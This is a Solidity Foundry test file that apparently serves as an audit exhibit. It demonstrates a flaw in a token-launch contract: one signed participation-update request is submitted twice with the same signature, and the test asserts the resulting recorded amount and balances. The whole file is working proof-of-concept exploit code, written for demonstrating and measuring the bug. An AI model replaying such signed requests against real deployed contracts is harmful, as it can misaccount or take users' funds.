// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../Launch.Participate.t.sol";
import "../../src/Types.sol";

contract Exploit_212_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _setupLaunchGroup();
        bytes32 prevId = _createInitialParticipation();
        bytes32 newId = bytes32("new");
        UpdateParticipationRequest memory req = _createUpdateRequest(prevId, newId);
        bytes memory sig = _signRequest(abi.encode(req));

        _attacker(user1);
        _victim(user1);
        _protocol(address(launch));
        _measureToken(address(currency));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        vm.startPrank(user1);
        currency.approve(address(launch), 750 * 10 ** launch.tokenDecimals());
        launch.updateParticipation(req, sig);
        launch.updateParticipation(req, sig);
        vm.stopPrank();

        assertEq(
            launch.getParticipationInfo(newId).currencyAmount,
            750 * 10 ** launch.tokenDecimals(),
            "recorded amount"
        );
        assertEq(currency.balanceOf(user1), 500 * 10 ** launch.tokenDecimals(), "user1 balance");
    }

    function _createInitialParticipation() private returns (bytes32) {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: bytes32("prev"),
            userId: testUserId,
            userAddress: user1,
            tokenAmount: 500 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user1);
        currency.approve(address(launch), 500 * 10 ** launch.tokenDecimals());
        launch.participate(req, sig);
        vm.stopPrank();
        return req.launchParticipationId;
    }

    function _createUpdateRequest(bytes32 prevId, bytes32 newId)
        private
        view
        returns (UpdateParticipationRequest memory)
    {
        return UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: prevId,
            newLaunchParticipationId: newId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: 750 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
    }
}
